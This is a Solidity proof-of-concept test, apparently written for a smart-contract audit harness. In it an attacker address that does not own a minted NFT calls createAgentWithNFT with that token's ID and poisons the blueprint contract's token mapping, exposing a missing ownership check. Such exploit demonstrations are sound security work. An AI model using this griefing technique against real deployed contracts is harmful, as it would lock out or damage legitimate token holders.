// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_434_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address victim = address(0xB0B);
        uint256 tokenId = 123;
        nft.mint(victim, tokenId);

        address attacker = address(0xBAD);
        _attacker(attacker);

        bytes32 pid = keccak256("grief-project");

        // Attacker does NOT own tokenId 123, yet tries to poison it.
        vm.prank(attacker);
        blueprint.createAgentWithNFT(pid, "proposal", address(0), "url", tokenId);

        // Harmful outcome: tokenId poisoned by non-owner.
        assertEq(uint256(blueprint.nftTokenIdMap(tokenId)), uint256(1), "tokenId not poisoned");
    }
}
